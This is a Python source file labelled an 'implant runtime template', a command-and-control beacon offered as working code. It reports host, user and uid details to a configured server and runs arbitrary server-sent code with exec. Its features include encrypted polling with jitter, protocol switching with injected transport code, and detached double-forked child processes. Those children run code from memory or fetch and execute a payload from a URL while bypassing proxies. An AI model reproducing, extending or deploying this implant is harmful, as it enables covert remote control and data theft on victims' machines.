# Implant runtime template.
import base64
import getpass
import hashlib
import io
import json
import os
import platform
import random
import secrets
import socket
import ssl
import struct
import sys
import threading
import time
import traceback
import urllib.request
import zlib

CONFIG = __CONFIG_JSON__
SERVER_HOST = CONFIG["host"]
SERVER_PORT = int(CONFIG["port"])
PROTOCOL = CONFIG["protocol"]
BEACON_ID = CONFIG["beacon_id"]
PAYLOAD_TOKEN = CONFIG["payload_token"]
CLIENT_PUBLIC = ""
if CONFIG.get("dh_prime") and CONFIG.get("dh_server_pub"):
    _DH_PRIME = int(CONFIG["dh_prime"])
    _DH_PRIVATE = secrets.randbelow(_DH_PRIME - 3) + 2
    CLIENT_PUBLIC = str(pow(int(CONFIG.get("dh_generator", 2)), _DH_PRIVATE, _DH_PRIME))
    _DH_SHARED = pow(int(CONFIG["dh_server_pub"]), _DH_PRIVATE, _DH_PRIME)
    KEY = hashlib.sha256(
        str(_DH_SHARED).encode("ascii") + b"kx-v1" + BEACON_ID.encode("utf-8")
    ).digest()
else:
    # Backward compatibility for payloads generated before DH support.
    KEY = base64.b64decode(CONFIG["key_b64"])

_ORIG_STDOUT = sys.stdout
_ORIG_STDERR = sys.stderr
_CAPTURE = threading.local()


def _safe_text(value, default=""):
    if value is None:
        value = default
    if sys.version_info[0] < 3:
        unicode_type = type(u"")
        if isinstance(value, unicode_type):
            return value
        if isinstance(value, str):
            return value.decode("utf-8", "replace")
        try:
            return unicode_type(value)
        except Exception:
            try:
                return unicode_type(str(value), "utf-8", "replace")
            except Exception:
                return unicode_type("")
    if isinstance(value, bytes):
        return value.decode("utf-8", "replace")
    return str(value)


def _to_text_deep(value):
    if sys.version_info[0] < 3:
        unicode_type = type(u"")
        if isinstance(value, unicode_type):
            return value
        if isinstance(value, str):
            return value.decode("utf-8", "replace")
    elif isinstance(value, bytes):
        return value.decode("utf-8", "replace")
    if isinstance(value, dict):
        return dict((_to_text_deep(key), _to_text_deep(item)) for key, item in value.items())
    if isinstance(value, (list, tuple)):
        return [_to_text_deep(item) for item in value]
    return value


class _ThreadWriter:
    def __init__(self, original):
        self.original = original

    def write(self, text):
        if sys.version_info[0] < 3:
            unicode_type = type(u"")
            if not isinstance(text, unicode_type):
                if isinstance(text, str):
                    text = text.decode("utf-8", "replace")
                else:
                    try:
                        text = unicode_type(text)
                    except Exception:
                        text = unicode_type(str(text), "utf-8", "replace")
        buffer = getattr(_CAPTURE, "buffer", None)
        if buffer is not None:
            buffer.write(text)
        else:
            if sys.version_info[0] < 3 and isinstance(text, type(u"")):
                text = text.encode("utf-8", "replace")
            self.original.write(text)

    def flush(self):
        buffer = getattr(_CAPTURE, "buffer", None)
        if buffer is not None:
            buffer.flush()
        else:
            self.original.flush()

    def isatty(self):
        return False

    @property
    def encoding(self):
        return "utf-8"


sys.stdout = _ThreadWriter(_ORIG_STDOUT)
sys.stderr = _ThreadWriter(_ORIG_STDERR)


class RuntimeView:
    def __init__(self, g):
        self._g = g
        self.beacon = g["beacon"]
        self.shared = g["shared"]
        self.task = None

    @property
    def globals(self):
        return self._g["globals"]

    def emit(self, text):
        print(text)

    def stringify(self, value):
        try:
            return json.dumps(_to_text_deep(value), ensure_ascii=False, indent=2, default=_safe_text)
        except Exception:
            return _safe_text(repr(value))

    def set_global(self, name, value):
        self._g["globals"][name] = value
        return True

    def get_global(self, name, default=None):
        return self._g["globals"].get(name, default)

    def prepare_upgrade(self, payload):
        with G["lock"]:
            G["pending_upgrade"] = dict(payload)
        return {"ok": True, "pending": True, "upgrade": dict(payload)}

    def track_process(self, proc):
        task_id = (self.task or {}).get("id")
        if task_id:
            with G["lock"]:
                if task_id in G["active_tasks"]:
                    G["active_tasks"][task_id]["process"] = proc
        return proc

    def untrack_process(self, proc=None):
        task_id = (self.task or {}).get("id")
        if task_id:
            with G["lock"]:
                entry = G["active_tasks"].get(task_id)
                if entry and (proc is None or entry.get("process") is proc):
                    entry.pop("process", None)

    def schedule_shutdown(self):
        with G["lock"]:
            G["shutdown_after_result"] = True
        return {"ok": True, "shutdown": "after_result"}

    def _fork_request(self):
        inner = {
            "kind": "fork_provision",
            "sent_at": time.time(),
            "nonce": secrets.token_hex(16),
            "protocol": G["protocol"],
        }
        outer = _outer_request(inner)
        response_outer = _transport_request(outer)
        raw = open_seal(KEY, base64.b64decode(response_outer["data"]), b"channel-out")
        return json.loads(raw.decode("utf-8"))

    def fork_independent(self):
        import subprocess
        import sys
        result = self._fork_request()
        if not isinstance(result, dict):
            return {"ok": False, "error": "fork bootstrap provisioning returned invalid response"}
        launcher = str(result.get("bootstrap_launcher") or "")
        download_url = str(result.get("download_url") or "")
        if not launcher and not download_url:
            return {"ok": False, "error": result.get("error") or "fork bootstrap provisioning failed"}
        env = dict(os.environ)
        delivery = "stdin_memory" if launcher else "download_url"
        try:
            if launcher:
                # Preferred path: execute the compressed bootstrap launcher
                # directly from memory through stdin.  No data-plane download,
                # no proxy dependency, no shell and no target-side file.
                child_loader = 'import sys;exec(sys.stdin.read())'
                if os.name == "nt":
                    flags = getattr(subprocess, "DETACHED_PROCESS", 0) | getattr(subprocess, "CREATE_NEW_PROCESS_GROUP", 0)
                    proc = subprocess.Popen(
                        [sys.executable, "-c", child_loader],
                        stdin=subprocess.PIPE,
                        stdout=subprocess.DEVNULL,
                        stderr=subprocess.DEVNULL,
                        close_fds=False,
                        creationflags=flags,
                        shell=False,
                        env=env,
                    )
                else:
                    # Double-fork before exec so the final registration process
                    # is reparented to init and does not belong to the parent
                    # Beacon's process tree.  stdin pipe is inherited through
                    # both forks and the final exec.
                    daemon = (
                        "import os,sys;"
                        "p=os.fork();"
                        "os._exit(0) if p>0 else None;"
                        "os.setsid();"
                        "q=os.fork();"
                        "os._exit(0) if q>0 else None;"
                        "os.execv(sys.executable,[sys.executable,'-c',sys.argv[1]])"
                    )
                    proc = subprocess.Popen(
                        [sys.executable, "-c", daemon, child_loader],
                        stdin=subprocess.PIPE,
                        stdout=subprocess.DEVNULL,
                        stderr=subprocess.DEVNULL,
                        close_fds=True,
                        shell=False,
                        env=env,
                    )
                try:
                    proc.stdin.write(launcher.encode("utf-8"))
                    proc.stdin.flush()
                finally:
                    try:
                        proc.stdin.close()
                    except Exception:
                        pass
            else:
                # Backward-compatible fallback for older servers that only
                # return a download URL.  Bypass environment HTTP proxies.
                loader = (
                    "import sys,urllib.request as u;"
                    "op=u.build_opener(u.ProxyHandler({}));"
                    "exec(op.open(sys.argv[1],timeout=30).read())"
                )
                if os.name == "nt":
                    flags = getattr(subprocess, "DETACHED_PROCESS", 0) | getattr(subprocess, "CREATE_NEW_PROCESS_GROUP", 0)
                    proc = subprocess.Popen(
                        [sys.executable, "-c", loader, download_url],
                        stdin=subprocess.DEVNULL,
                        stdout=subprocess.DEVNULL,
                        stderr=subprocess.DEVNULL,
                        close_fds=False,
                        creationflags=flags,
                        shell=False,
                        env=env,
                    )
                else:
                    daemon = (
                        "import os,sys;"
                        "p=os.fork();"
                        "os._exit(0) if p>0 else None;"
                        "os.setsid();"
                        "q=os.fork();"
                        "os._exit(0) if q>0 else None;"
                        "os.execv(sys.executable,[sys.executable,'-c',sys.argv[1],sys.argv[2]])"
                    )
                    proc = subprocess.Popen(
                        [sys.executable, "-c", daemon, loader, download_url],
                        stdin=subprocess.DEVNULL,
                        stdout=subprocess.DEVNULL,
                        stderr=subprocess.DEVNULL,
                        close_fds=True,
                        shell=False,
                        env=env,
                    )
        except Exception as exc:
            return {"ok": False, "error": f"fork bootstrap spawn failed: {exc}"}
        return {
            "ok": True,
            "mode": "detached_registration",
            "pid": proc.pid,
            "deployment_id": result.get("deployment_id", ""),
            "delivery": delivery,
            "registration_flow": True,
        }

    def exec_snippet(self, code):
        local = {"__name__": "__snippet__", "runtime": self, "args": {}}
        exec(compile(code, "<snippet>", "exec"), self._g, local)
        if "__result__" in local:
            return local["__result__"]
        return None

    def control(self, action, args):
        if action == "cancel_task":
            return G["control"].cancel_task(str(args.get("task_id", "")))
        if action == "list_tasks":
            return G["control"].list_tasks()
        if action == "set_interval":
            G["control"].set_interval(float(args.get("interval", CONFIG["initial_interval"])))
            return {"ok": True}
        if action == "set_runtime_settings":
            return G["control"].set_runtime_settings(args)
        if action == "protocol_switch":
            return G["control"].protocol_switch(args)
        return {"ok": False, "error": f"unknown control: {action}"}


class Control:
    def cancel_task(self, task_id):
        with G["lock"]:
            entry = G["active_tasks"].get(task_id)
        if not entry:
            return {"ok": False, "error": "task not running"}
        entry["cancel"].set()
        proc = entry.get("process")
        if proc is not None:
            try:
                if proc.poll() is None:
                    if os.name == "nt":
                        # Terminate the whole Windows process tree so cmd.exe
                        # wrappers and child programs do not keep pipes open.
                        try:
                            import subprocess
                            subprocess.run(
                                ["taskkill.exe", "/F", "/T", "/PID", str(proc.pid)],
                                stdout=subprocess.DEVNULL,
                                stderr=subprocess.DEVNULL,
                                timeout=5,
                            )
                        except Exception:
                            pass
                    if proc.poll() is None:
                        proc.terminate()
                    try:
                        proc.wait(timeout=2)
                    except Exception:
                        if proc.poll() is None:
                            proc.kill()
            except Exception:
                pass
        thread_id = entry.get("thread_id")
        if thread_id:
            try:
                import ctypes

                ctypes.pythonapi.PyThreadState_SetAsyncExc(ctypes.c_ulong(thread_id), ctypes.py_object(SystemExit))
            except Exception:
                pass
        return {"ok": True, "task_id": task_id}

    def list_tasks(self):
        now = time.time()
        with G["lock"]:
            return [
                {
                    "task_id": key,
                    "thread_id": value.get("thread_id"),
                    "started_at": value.get("started_at"),
                    "elapsed": round(now - float(value.get("started_at", now)), 2),
                    "plugin": value.get("plugin"),
                    "display": value.get("display"),
                    "mode": value.get("mode", "plugin"),
                }
                for key, value in G["active_tasks"].items()
            ]

    def set_interval(self, interval):
        G["heartbeat"]["current"] = max(float(CONFIG["fast_interval"]), min(float(CONFIG["slow_interval"]), float(interval)))

    def set_runtime_settings(self, args):
        fast = max(1.0, min(float(args.get("fast_interval", CONFIG["fast_interval"])), 600.0))
        slow = max(fast, min(float(args.get("slow_interval", CONFIG["slow_interval"])), 3600.0))
        finish = max(0.0, min(float(args.get("finish_delay", CONFIG["finish_delay"])), 300.0))
        jitter = max(0.0, min(float(args.get("jitter", CONFIG["jitter"])), 0.9))
        concurrency = max(1, min(int(args.get("max_concurrent_tasks", CONFIG.get("max_concurrent_tasks", 8))), 64))
        current = float(args.get("current_interval", G["heartbeat"].get("current", CONFIG["initial_interval"])))
        current = max(fast, min(slow, current))
        CONFIG["fast_interval"] = fast
        CONFIG["slow_interval"] = slow
        CONFIG["finish_delay"] = finish
        CONFIG["jitter"] = jitter
        CONFIG["max_concurrent_tasks"] = concurrency
        CONFIG["initial_interval"] = current
        G["interval_override"] = current
        G["heartbeat"].update({
            "current": current,
            "fast_interval": fast,
            "slow_interval": slow,
            "finish_delay": finish,
            "jitter": jitter,
            "max_concurrent_tasks": concurrency,
        })
        return {"ok": True, "settings": dict(G["heartbeat"])}

    def protocol_switch(self, args):
        global SERVER_HOST, SERVER_PORT, KEY, PAYLOAD_TOKEN
        import urllib.parse
        target = str(args.get("protocol") or G["protocol"]).lower()
        if target not in {"tcp", "udp", "http", "https", "dns"}:
            return {"ok": False, "error": "unsupported protocol"}
        host = str(args.get("host") or "").strip()
        port = int(args.get("port") or 0)
        url = str(args.get("url") or "").strip()
        if url:
            parsed = urllib.parse.urlparse(url)
            if parsed.hostname:
                host = parsed.hostname
            if parsed.port:
                port = parsed.port
        if not host:
            return {"ok": False, "error": "host or url is required"}
        if not port:
            return {"ok": False, "error": "port is required"}
        transport_code = str(args.get("transport_code", "") or "")
        if transport_code:
            try:
                exec(compile(transport_code, "<protocol-transport-upgrade>", "exec"), globals())
            except Exception as exc:
                return {"ok": False, "error": f"transport code injection failed: {exc}"}
        fallback_after = args.get("fallback_after_seconds", CONFIG.get("fallback_after_seconds", 300))
        G["fallback_after"] = max(5.0, min(float(fallback_after), 86400.0))
        G["fallback_failure_since"] = None
        G["fallback"] = {
            "protocol": G["protocol"],
            "host": G["server_host"],
            "port": G["server_port"],
        }
        G["server_host"] = host
        G["server_port"] = port
        SERVER_HOST = host
        SERVER_PORT = port
        if args.get("key"):
            try:
                KEY = base64.b64decode(str(args["key"]))
                if len(KEY) != 32:
                    return {"ok": False, "error": "key must be 32 bytes base64"}
            except Exception:
                return {"ok": False, "error": "invalid base64 key"}
        if args.get("token"):
            PAYLOAD_TOKEN = str(args["token"])
        G["protocol"] = target
        G["globals"]["protocol"] = target
        G["failures"] = 0
        return {"ok": True, "protocol": target, "host": host, "port": port, "token": PAYLOAD_TOKEN, "key_updated": bool(args.get("key"))}


G = {
    "beacon_id": BEACON_ID,
    "protocol": PROTOCOL,
    "server_host": SERVER_HOST,
    "server_port": SERVER_PORT,
    "fallback": {
        "protocol": CONFIG.get("initial_protocol", PROTOCOL),
        "host": CONFIG.get("initial_host", SERVER_HOST),
        "port": int(CONFIG.get("initial_port", SERVER_PORT)),
    },
    "fallback_after": float(CONFIG.get("fallback_after_seconds", 300)),
    "fallback_failure_since": None,
    "failures": 0,
    "beacon": {
        "hostname": _safe_text(socket.gethostname()),
        "platform": "windows" if os.name == "nt" else "linux",
        "username": _safe_text(getpass.getuser()),
        "uid": (os.getuid() if hasattr(os, "getuid") else None),
        "euid": (os.geteuid() if hasattr(os, "geteuid") else None),
        "python_version": _safe_text(platform.python_version()),
        "python_template_id": _safe_text(CONFIG.get("python_template_id") or ""),
        "python_template_name": _safe_text(CONFIG.get("python_template_name") or ""),
        "python_profile": _safe_text(CONFIG.get("python_profile") or "py3_modern"),
    },
    "lock": threading.RLock(),
    "active_tasks": {},
    "results": [],
    "pending_task_acks": [],
    "seen_task_ids": set(),
    "ack_due": False,
    "interval_override": None,
    "forked": False,
    "pending_upgrade": None,
    "shutdown_after_result": False,
    "shared": {},
    "globals": {},
    "heartbeat": {
        "current": float(CONFIG["initial_interval"]),
        "fast_interval": float(CONFIG["fast_interval"]),
        "slow_interval": float(CONFIG["slow_interval"]),
        "finish_delay": float(CONFIG["finish_delay"]),
        "jitter": float(CONFIG["jitter"]),
        "max_concurrent_tasks": int(CONFIG.get("max_concurrent_tasks", 8)),
        "idle_rounds": 0,
        "dispatch_total": 0,
        "last_dispatch_at": 0,
        "failures": 0,
        "last_poll_at": 0,
        "next_poll_at": 0,
    },
}
G["control"] = Control()
RUNTIME = RuntimeView(G)
LAST_RESULT_AT = 0.0


def _jsonable(value):
    try:
        json.dumps(value)
        return value
    except Exception:
        return repr(value)


def _apply_pending_upgrade():
    global KEY, PAYLOAD_TOKEN, SERVER_HOST, SERVER_PORT
    import urllib.parse
    with G["lock"]:
        payload = G.get("pending_upgrade")
        G["pending_upgrade"] = None
    if not payload:
        return
    if payload.get("key"):
        try:
            value = base64.b64decode(str(payload["key"]))
            if len(value) == 32:
                KEY = value
        except Exception:
            pass
    if payload.get("token"):
        PAYLOAD_TOKEN = str(payload["token"])
    host = str(payload.get("host") or "").strip()
    port = int(payload.get("port") or 0)
    url = str(payload.get("url") or "").strip()
    if url:
        parsed = urllib.parse.urlparse(url)
        if parsed.hostname:
            host = parsed.hostname
        if parsed.port:
            port = parsed.port
    if host:
        SERVER_HOST = host
        G["server_host"] = host
    if port:
        SERVER_PORT = port
        G["server_port"] = port
    target_protocol = str(payload.get("protocol") or G.get("protocol") or "")
    code = str(payload.get("transport_code", "") or "")
    if code:
        try:
            exec(compile(code, "<transport-upgrade>", "exec"), globals())
        except Exception:
            G["upgrade_error"] = "transport injection failed"
            return
    if target_protocol and target_protocol not in _TRANSPORTS:
        G["upgrade_error"] = f"transport for protocol {target_protocol!r} is not injected"
        return
    if target_protocol:
        G["protocol"] = target_protocol
        G["globals"]["protocol"] = target_protocol
    G["failures"] = 0

def _outer_request(inner):
    raw = json.dumps(_to_text_deep(inner), ensure_ascii=False).encode("utf-8")
    sealed = seal(KEY, raw, b"channel-in")
    request = {"payload_token": PAYLOAD_TOKEN, "data": base64.b64encode(sealed).decode("ascii")}
    if CLIENT_PUBLIC:
        request["client_pub"] = CLIENT_PUBLIC
    return request


_TRANSPORTS = {}


def _transport_request(outer):
    protocol = str(G.get("protocol", ""))
    transport = _TRANSPORTS.get(protocol)
    if not callable(transport):
        raise RuntimeError(f"transport for protocol {protocol!r} is not injected")
    return transport(outer)


MAX_RESULT_BYTES = 24 * 1024
RESULT_CHUNK_BYTES = 12 * 1024

def _result_size(result):
    return len(json.dumps(_to_text_deep(result), ensure_ascii=False).encode("utf-8"))

def _poll_result_batch():
    with G["lock"]:
        snapshot = list(G["results"])
    batch = []
    total = 0
    for result in snapshot:
        size = _result_size(result)
        if batch and total + size > MAX_RESULT_BYTES:
            break
        batch.append(result)
        total += size
        if total >= MAX_RESULT_BYTES:
            break
    return batch, len(snapshot)

def _queue_result(result):
    raw = json.dumps(_to_text_deep(result), ensure_ascii=False).encode("utf-8")
    result_id = result["task_id"]
    with G["lock"]:
        if len(raw) <= MAX_RESULT_BYTES:
            result["result_id"] = result_id
            G["results"].append(result)
            return
        total = (len(raw) + RESULT_CHUNK_BYTES - 1) // RESULT_CHUNK_BYTES
        digest = hashlib.sha256(raw).hexdigest()
        for index in range(total):
            chunk = raw[index * RESULT_CHUNK_BYTES:(index + 1) * RESULT_CHUNK_BYTES]
            G["results"].append({
                "kind": "result_chunk",
                "result_id": f"{result_id}:c{index}",
                "task_id": result_id,
                "chunk_index": index,
                "chunk_total": total,
                "chunk_hash": digest,
                "chunk_b64": base64.b64encode(chunk).decode("ascii"),
            })

def _poll_once():
    snapshot, pending_count = _poll_result_batch()
    beacon_snapshot = dict(G["beacon"])
    beacon_snapshot["cwd"] = os.getcwd()
    request_id = "req_" + secrets.token_hex(16)
    attempts = 3 if G["protocol"] == "udp" else 1
    response = None
    sent_acks = set()
    last_error = None
    for attempt in range(attempts):
        with G["lock"]:
            task_ack = list(G["pending_task_acks"])
            G["heartbeat"]["active_tasks"] = len(G["active_tasks"])
        sent_acks = set(task_ack)
        inner = {
            "kind": "poll",
            "request_id": request_id,
            "beacon": beacon_snapshot,
            "protocol": G["protocol"],
            "results": snapshot,
            "task_ack": task_ack,
            "heartbeat": dict(G["heartbeat"]),
        }
        if CONFIG.get("replay_protection"):
            inner["sent_at"] = time.time()
            inner["nonce"] = secrets.token_hex(16)
        outer = _outer_request(inner)
        try:
            response_outer = _transport_request(outer)
            raw = open_seal(KEY, base64.b64decode(response_outer["data"]), b"channel-out")
            candidate = json.loads(raw.decode("utf-8"))
            if candidate.get("request_id") and candidate.get("request_id") != request_id:
                raise RuntimeError("UDP response request_id mismatch")
            response = candidate
            break
        except Exception as exc:
            last_error = exc
            if attempt + 1 >= attempts:
                raise
            time.sleep(0.15)
    if response is None:
        raise last_error or RuntimeError("poll failed")
    if sent_acks:
        with G["lock"]:
            G["pending_task_acks"] = [item for item in G["pending_task_acks"] if item not in sent_acks]
    acked = set(response.get("ack_results", []))
    if acked:
        with G["lock"]:
            G["results"] = [item for item in G["results"] if item.get("result_id") not in acked and item.get("task_id") not in acked]
    tasks = response.get("tasks", [])
    if tasks:
        with G["lock"]:
            for task in tasks:
                task_id = str(task.get("task_id", ""))
                if task_id and task_id not in G["pending_task_acks"]:
                    G["pending_task_acks"].append(task_id)
            G["ack_due"] = True
    for task in tasks:
        _start_task(task)
    if response.get("upgrade_apply"):
        _apply_pending_upgrade()
    if G.get("shutdown_after_result") and snapshot:
        os._exit(0)
    return len(tasks), response

def _start_task(task):
    task_id = task["task_id"]
    source = task.get("source", "")
    args = task.get("args", {}) or {}
    plugin_name = task.get("plugin")
    display = task.get("display")
    mode = task.get("mode", "plugin")
    with G["lock"]:
        if task_id in G["active_tasks"] or task_id in G["seen_task_ids"]:
            return
        G["seen_task_ids"].add(task_id)
        if len(G["seen_task_ids"]) > 2048:
            G["seen_task_ids"] = set(list(G["seen_task_ids"])[-1024:])
        G["active_tasks"][task_id] = {
            "thread_id": None,
            "cancel": threading.Event(),
            "started_at": time.time(),
            "plugin": plugin_name,
            "display": display,
            "mode": mode,
        }
    thread = threading.Thread(
        target=_run_task,
        args=(task_id, source, args, plugin_name, display, mode),
        daemon=True,
    )
    thread.start()


def _run_task(task_id, source="", args=None, plugin_name=None, display=None, mode=None):
    # Backward-compatible call form for callers that still pass a task dict.
    if isinstance(task_id, dict):
        task = task_id
        task_id = str(task.get("task_id", ""))
        if source == "":
            source = task.get("source", "")
        if args is None:
            args = task.get("args", {}) or {}
        plugin_name = task.get("plugin")
        display = task.get("display")
        mode = task.get("mode", "plugin")
    task_id = str(task_id or "")
    source = source or ""
    args = args or {}
    mode = mode or "plugin"
    buffer = io.StringIO()
    _CAPTURE.buffer = buffer
    error = ""
    data = None
    with G["lock"]:
        if task_id in G["active_tasks"]:
            try:
                _thread_id = threading.get_ident()
            except Exception:
                _thread_id = None
            G["active_tasks"][task_id]["thread_id"] = _thread_id
    try:
        task_runtime = RuntimeView(G)
        task_runtime.task = {"id": task_id, "plugin": plugin_name, "display": display}
        task_globals = dict(G)
        task_globals.update({"__name__": "__implant_task__", "args": args, "runtime": task_runtime, "RUNTIME": task_runtime})
        exec(compile(source, "<task:%s>" % task_id, "exec"), task_globals, task_globals)
        if mode == "script":
            if "__result__" in task_globals:
                data = task_globals["__result__"]
        else:
            fn = task_globals.get("run")
            if not callable(fn):
                raise RuntimeError("plugin has no run(runtime, args)")
            data = fn(task_runtime, args)
    except SystemExit:
        error = "cancelled"
    except BaseException as exc:
        error = _safe_text("%s: %s\n%s" % (type(exc).__name__, exc, traceback.format_exc()))
    finally:
        _CAPTURE.buffer = None
    with G["lock"]:
        active_entry = G["active_tasks"].get(task_id)
        if active_entry and active_entry.get("cancel") is not None and active_entry["cancel"].is_set() and not error:
            error = "cancelled"
    output = buffer.getvalue()
    if not output and data is not None:
        output = RUNTIME.stringify(data)
    result = {
        "task_id": task_id,
        "output": output,
        "error": error,
        "data": _jsonable(data) if data is not None else None,
    }
    with G["lock"]:
        G["active_tasks"].pop(task_id, None)
    _queue_result(result)
    global LAST_RESULT_AT
    LAST_RESULT_AT = time.time()



def _jitter(interval):
    ratio = float(CONFIG.get("jitter", 0.2))
    return max(0.1, interval * (1.0 + random.uniform(-ratio, ratio)))


def main():
    interval = float(CONFIG["initial_interval"])
    next_poll = time.time()
    result_retry_at = 0.0
    while True:
        with G["lock"]:
            override = G.get("interval_override")
            if override is not None:
                interval = float(override)
                G["interval_override"] = None
                next_poll = min(next_poll, time.time())
        now = time.time()
        with G["lock"]:
            force_ack_poll = bool(G.pop("ack_due", False))
        has_results = bool(G["results"])
        result_due = has_results and (now - LAST_RESULT_AT >= float(CONFIG["finish_delay"])) and now >= result_retry_at
        if now >= next_poll or result_due or force_ack_poll:
            try:
                task_count, response = _poll_once()
                if task_count > 0 or G["active_tasks"]:
                    interval = max(float(CONFIG["fast_interval"]), interval * 0.7)
                else:
                    interval = min(float(CONFIG["slow_interval"]), interval + 1.0)
                hint = response.get("interval_hint")
                if hint:
                    interval = float(hint)
                G["failures"] = 0
                G["fallback_failure_since"] = None
                next_poll = time.time() + _jitter(interval)
                if task_count > 0:
                    G["heartbeat"]["idle_rounds"] = 0
                    G["heartbeat"]["dispatch_total"] = int(G["heartbeat"].get("dispatch_total", 0)) + task_count
                    G["heartbeat"]["last_dispatch_at"] = time.time()
                else:
                    G["heartbeat"]["idle_rounds"] = int(G["heartbeat"].get("idle_rounds", 0)) + 1
                G["heartbeat"].update({
                    "current": interval,
                    "fast_interval": float(CONFIG["fast_interval"]),
                    "slow_interval": float(CONFIG["slow_interval"]),
                    "finish_delay": float(CONFIG["finish_delay"]),
                    "jitter": float(CONFIG["jitter"]),
                    "max_concurrent_tasks": int(CONFIG.get("max_concurrent_tasks", 8)),
                    "failures": G["failures"],
                    "last_poll_at": time.time(),
                    "next_poll_at": next_poll,
                })
            except Exception:
                G["failures"] = int(G.get("failures", 0)) + 1
                fallback = G.get("fallback") or {}
                failed_protocol = G["protocol"]
                if fallback and failed_protocol != fallback.get("protocol"):
                    now_failure = time.time()
                    if G.get("fallback_failure_since") is None:
                        G["fallback_failure_since"] = now_failure
                    elapsed = now_failure - float(G["fallback_failure_since"])
                    if elapsed >= float(G.get("fallback_after", CONFIG.get("fallback_after_seconds", 300))):
                        target_protocol = fallback.get("protocol", CONFIG.get("initial_protocol", PROTOCOL))
                        if target_protocol in _TRANSPORTS:
                            G["protocol"] = target_protocol
                            G["server_host"] = fallback.get("host", CONFIG.get("initial_host", SERVER_HOST))
                            G["server_port"] = int(fallback.get("port", CONFIG.get("initial_port", SERVER_PORT)))
                            G["failures"] = 0
                            G["fallback"] = None
                            G["fallback_failure_since"] = None
                            next_poll = time.time()
                            G["heartbeat"].update({
                                "protocol": G["protocol"],
                                "fallback": "applied",
                                "failures": 0,
                            })
                            time.sleep(0.2)
                            continue
                # Retain a count-based emergency fallback as a last resort.
                if G["failures"] >= 30 and fallback and G["protocol"] != fallback.get("protocol"):
                    target_protocol = fallback.get("protocol", CONFIG.get("initial_protocol", PROTOCOL))
                    if target_protocol in _TRANSPORTS:
                        G["protocol"] = target_protocol
                        G["server_host"] = fallback.get("host", CONFIG.get("initial_host", SERVER_HOST))
                        G["server_port"] = int(fallback.get("port", CONFIG.get("initial_port", SERVER_PORT)))
                        G["failures"] = 0
                        G["fallback"] = None
                        G["fallback_failure_since"] = None
                interval = min(float(CONFIG["slow_interval"]), interval + 1.0)
                next_poll = time.time() + _jitter(interval)
                G["heartbeat"].update({
                    "current": interval,
                    "failures": G["failures"],
                    "last_poll_at": time.time(),
                    "next_poll_at": next_poll,
                })
        time.sleep(0.2)


# __TRANSPORT_CODE__

main()
